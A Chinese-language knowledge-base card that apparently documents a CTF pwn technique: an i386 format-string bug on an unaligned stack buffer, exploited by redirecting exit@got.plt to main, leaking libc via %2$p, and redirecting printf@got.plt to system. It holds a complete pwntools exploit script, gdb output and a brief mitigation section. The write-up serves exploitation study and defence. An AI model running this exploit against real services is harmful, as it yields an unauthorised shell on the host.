---
id: binary-pwn-format-string-i386-unaligned-buffer-exit-got-loop-stdin-leak-system
title: i386 栈上格式化字符串缓冲区未 4 字节对齐：格式串尾部补 2 字节到对齐后再追加目标地址；先改 exit@got.plt 回 main 取得循环，用 %2$p 泄 _IO_2_1_stdin_ 得 libc，再把 printf@got.plt 改成 system
type: scenario
domain: binary
path: binary/pwn/format-string
technique: i386-format-string-unaligned-buffer-exit-got-loop-stdin-leak-got-system
tags:
- pwn
- format-string
- i386
- got-overwrite
- exit-got
- libc-leak
- hhn
- hn
- partial-relro
- stack-alignment
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1346
  verified_at: '2026-12-17T05:09:26+08:00'
  notes: 已对照原文全文与图01核对：i386 Partial RELRO/No canary/No PIE、fgets(&s,50)+printf(&s)+exit(0)、图01 format 0xffffd45a 未 4 字节对齐且 arg2 为 _IO_2_1_stdin_、ljust(34) 补 2 字节对齐、11+8/11+9 参数槽、exit@got.plt 0x804A01C→main 0x804851B、%2$p 泄 libc、printf@got.plt→system 与原文 PoC 一致。已按规则把 PoC 中 ELF 文件名的题目名改为中性 ./challenge（知识卡与 staging 草稿同步）。未设 affected_versions；未执行 PoC。
url: /docs/binary/pwn/format-string/binary-pwn-format-string-i386-unaligned-buffer-exit-got-loop-stdin-leak-system/
draft: false
kb_aliases:
- 栈上格式化字符串未对齐
- 格式化字符串补 2 字节对齐
- i386 格式化字符串 GOT
- exit@got.plt 改 main 循环
- _IO_2_1_stdin_ 泄 libc
- printf@got.plt 改 system
- '%2$p 泄 libc'
---

## 一句话结论

i386 的 echo 服务在栈上 `char s` 上做 `fgets(&s, 50, stdin); printf(&s); exit(0);`。该缓冲区地址不是 4 字节对齐（地址 % 4 == 2），构造格式化字符串任意地址写时要在格式串尾部补 2 字节（如 `ljust(34, 'a')`）后再追加 `p32` 目标地址，地址才会落在 4 字节栈槽上。先 `%hhn` 两次把 `exit@got.plt` 改成 `main` 令程序循环取得多次输入，再用 `%2$p` 读出栈上残留的 `_IO_2_1_stdin_` 得 libc，最后把 `printf@got.plt` 改成 `system`，下一轮输入 `/bin/sh` 即执行。

## 原理

- **程序形态**：`main`（noreturn）里 `char s [esp+0x1A] [ebp-0x3E]`；`fgets(&s, 50, stdin); printf(&s); exit(0);`。典型 `printf(user_input)`，而且只打一次就 `exit(0)`。保护为 i386-32-little、Partial RELRO、No canary、NX enabled、No PIE (0x8048000)。
- **对齐坑**：gdb 在 `call printf` 处（0x08048593）断下可见 s 的起始地址不是 4 的倍数（如 0xffffd45a，%4==2）。32 位 cdecl 下 printf 按 4 字节槽读取可变参数，追加在格式串尾部的 p32 目标地址必须与栈槽边界对齐，才能被 `%k$hhn` 当指针参数引用：把格式串前缀长度取 34（34 % 4 == 2），叠加缓冲区起始地址的 +2 偏移正好对齐；此时两个 p32 分别落在第 19、20 个位置参数（原文写作 `%{11+8}$hhn`、`%{11+9}$hhn`）。
- **exit@got.plt → main 取得循环**：printf 后立即 `exit(0)`，单次打不完。第一轮把 `exit@got.plt`（0x804A01C）改成 `main`（0x804851B）：低字节 0x1b 用 `%27c%19$hhn`，次字节 0x85（0x1b+0x6a）用 `%106c%20$hhn`；`exit@got.plt` 低 2 字节变为 0x851B，`exit(0)` 实际跳回 main，程序进入循环。
- **libc 泄露**：循环后每轮仍 `printf(&s)`。栈上第 2 个可变参数槽恰为 `_IO_2_1_stdin_` 指针（前面 `setbuf(stdin, 0)` 留在栈上的 FILE* 残留）。发 `%2$p` 读到的十六进制值即 `_IO_2_1_stdin_` 地址，减去 `libc.sym['_IO_2_1_stdin_']` 得 libc 基址（本题 libc 为 i386 2.23 系列，需与目标匹配）。
- **printf@got.plt → system**：用 `%hhn` 写低字节、`%hn` 写第 2~3 字节（`byte2 = (system & 0xffff00) >> 8`），同样 ljust(34) 后追加 `p32(printf@got)` 与 `p32(printf@got+1)`，走第 19/20 号参数写入。下一轮 fgets 读入 `/bin/sh`，`printf(s)` 变成 `system(s)`。

## 触发条件

- i386/32 位、Partial RELRO（GOT 可写）、No PIE（GOT 与 main 地址固定）、无 canary、NX 开启。
- `printf(user_input)` 且用户缓冲区在栈上；程序 printf 后马上 exit（需要先把 exit GOT 改成 main 等函数换取多次机会）。
- 输入缓冲区的栈地址未 4 字节对齐（或更一般地，追加地址前要按缓冲区地址算好对齐偏移）。
- 栈上某个位置参数槽恰好是 libc 指针（如 `setbuf` 残留的 `_IO_2_1_stdin_`）可用于泄 libc；或能用 `%s` 读 GOT。
- 已知目标 libc 版本以计算 system 与符号偏移。

## 利用步骤

1. checksec：i386、Partial RELRO、No canary、No PIE；IDA 看 main 里 `fgets(&s, 50, stdin); printf(&s); exit(0);`。
2. gdb 在 printf 调用处断下：确认 s 地址（例如 0xffffd45a，%4==2）与可变参数槽（第 2 槽 = `_IO_2_1_stdin_`）。
3. 第一轮：构造 `%27c%19$hhn%106c%20$hhn`，`ljust(34, 'a')`，追加 `p32(exit_got) + p32(exit_got + 1)` → exit@got.plt 变成 main，程序回到 main。
4. 第二轮：发 `%2$p`，读出 `_IO_2_1_stdin_` → `libc.address = leak - libc.sym['_IO_2_1_stdin_']`。
5. 第三轮：计算 system 地址；`%{low}c%19$hhn` + `%{hi-low}c%20$hn`，`ljust(34, 'a')`，追加 `p32(printf_got) + p32(printf_got + 1)` → printf@got.plt = system。
6. 第四轮发 `/bin/sh`，`printf(&s)` 实际执行 `system("/bin/sh")`。

## PoC

```python
from pwn import *

p = remote('HOST', 9002)
elf = ELF('./challenge')
libc = ELF('./libc6-i386_2.23-0ubuntu10_amd64.so')

# 1) exit@got.plt -> main，取得循环
main_addr = 0x804851B
exit_got = 0x804A01C
byte1 = main_addr & 0xff
byte2 = (main_addr & 0xff00) >> 8
payload = '%{}c%{}$hhn'.format(byte1, 11 + 8)
payload += '%{}c%{}$hhn'.format(byte2 - byte1, 11 + 9)
payload = payload.ljust(34, 'a')
payload += p32(exit_got) + p32(exit_got + 1)
p.sendlineafter('back.\n', payload)

# 2) 泄 libc：第 2 个参数槽为 _IO_2_1_stdin_
p.sendlineafter('back.\n', '%2$p')
libc.address = int(p.readline(), 16) - libc.sym['_IO_2_1_stdin_']

# 3) printf@got.plt -> system
system_addr = libc.sym['system']
byte1 = system_addr & 0xff
byte2 = (system_addr & 0xffff00) >> 8
payload = '%{}c%{}$hhn'.format(byte1, 11 + 8)
payload += '%{}c%{}$hn'.format(byte2 - byte1, 11 + 9)
payload = payload.ljust(34, 'a')
payload += p32(elf.got['printf']) + p32(elf.got['printf'] + 1)
p.sendlineafter('back.\n', payload)

p.interactive()   # 下一轮发送 /bin/sh
```

gdb 观察到的栈（`call printf` 处，节选）：

```text
00:0000 esp 0xffffd430 -> 0xffffd45a <- 'aaaabbbbcccc\n'    # s 未 4 字节对齐
02:0008     0xffffd438 -> 0x7ffb45a0 (_IO_2_1_stdin_)      # %2$p 泄露源
```

## 变体与关联

- 关联：[[binary-pwn-format-string-got-hijack]]（通用 %n 覆写 GOT）、[[binary-pwn-format-string-64bit-address-appended-align-ascending-write]]（64 位追加地址同样要对齐并处理 `\x00` 截断）、[[ctf-pwn-got-write-granularity-exit-got-loop-ret2system]]（同样把 exit@GOT 改成菜单函数换取多次写）、[[binary-pwn-format-string-single-shot-fini-array-restart-got-system-plt]]（一次机会时用 fini_array 重启）。
- 变体：栈上缓冲区本就对齐时省略 pad 字节；64 位目标按 8 字节追加地址；没有 `_IO_2_1_stdin_` 残留时可换 `%s` 读 GOT 或 `%p` 扫栈；libc 版本未知时可多试几个常见 i386 libc（作者即试了多个版本才打中）。
- 边界：`fgets` 只读 50 字节（49 内容）→ 34+8=42 刚好够用，输入空间很紧；`%hn` 的第二段计数若小于第一段要加 0x10000 让低 16 位截断回绕。

## 检测与防御

- 用 `printf("%s", s)` / `fputs` 取代 `printf(s)`；编译加 `-Wformat-security` 与 `-D_FORTIFY_SOURCE=2`；Full RELRO 让 GOT 不可写；开 canary/PIE。
